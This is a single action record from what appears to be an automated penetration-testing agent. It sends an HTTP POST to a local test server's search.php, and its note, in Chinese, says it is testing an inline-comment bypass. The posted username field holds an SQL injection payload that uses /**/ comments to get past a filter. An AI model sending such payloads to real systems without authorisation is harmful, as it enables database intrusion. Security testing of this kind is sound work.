# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试内联注释绕过/**/OR/**/

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if response changes from 'filtered'","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=test'/**/OR/**/'1'='1","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"human_readable_thought":"测试内联注释绕过/**/OR/**/","identifier":"bypass_inline_comment","next_movements":[{"id":"bypass_url_encode","op":"done"},{"id":"bypass_inline_comment","op":"doing"}]}
```

